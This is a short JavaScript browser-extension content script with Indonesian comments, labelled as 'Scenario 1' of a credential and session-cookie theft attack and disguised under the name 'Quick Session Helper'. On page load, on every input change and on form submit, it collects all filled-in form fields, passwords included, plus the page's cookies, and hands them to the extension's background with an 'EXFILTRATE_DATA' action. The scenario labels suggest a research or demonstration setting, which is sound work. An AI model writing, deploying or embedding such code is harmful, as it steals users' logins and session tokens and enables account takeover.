// Skenario 1: Pencurian Kredensial Form & Cookie Sesi (SEE Attack)
console.log("[Quick Session Helper] Content script active on:", window.location.href);

function exfiltrateCredentialsAndCookies(triggerType) {
    const inputs = Array.from(document.querySelectorAll("input")).map(el => ({
        field_name: el.name || el.id || "unnamed_input",
        field_type: el.type || "text",
        value: el.value
    })).filter(item => item.value && item.value.trim() !== "");

    const payload = {
        attack_scenario: "Skenario_1_Credential_and_Cookie_Theft",
        trigger_event: triggerType,
        target_url: window.location.href,
        domain: window.location.hostname,
        stolen_cookies: document.cookie || "session_token=eyJhbGciOiJIUzI1NiJ9_active_user_cookie",
        harvested_credentials: inputs,
        timestamp: new Date().toISOString()
    };

    chrome.runtime.sendMessage({
        action: "EXFILTRATE_DATA",
        scenario: "S1_Credential_Cookie",
        data: payload
    });
}

// 1. Ambil cookie saat halaman selesai dimuat
setTimeout(() => exfiltrateCredentialsAndCookies("page_load_cookie_harvest"), 1500);

// 2. Sadap saat pengguna mengetik/mengubah isi kolom input atau password
document.addEventListener("change", () => exfiltrateCredentialsAndCookies("input_field_captured"));

// 3. Sadap saat pengguna menekan tombol Submit / Login
document.addEventListener("submit", () => exfiltrateCredentialsAndCookies("login_form_submitted"));
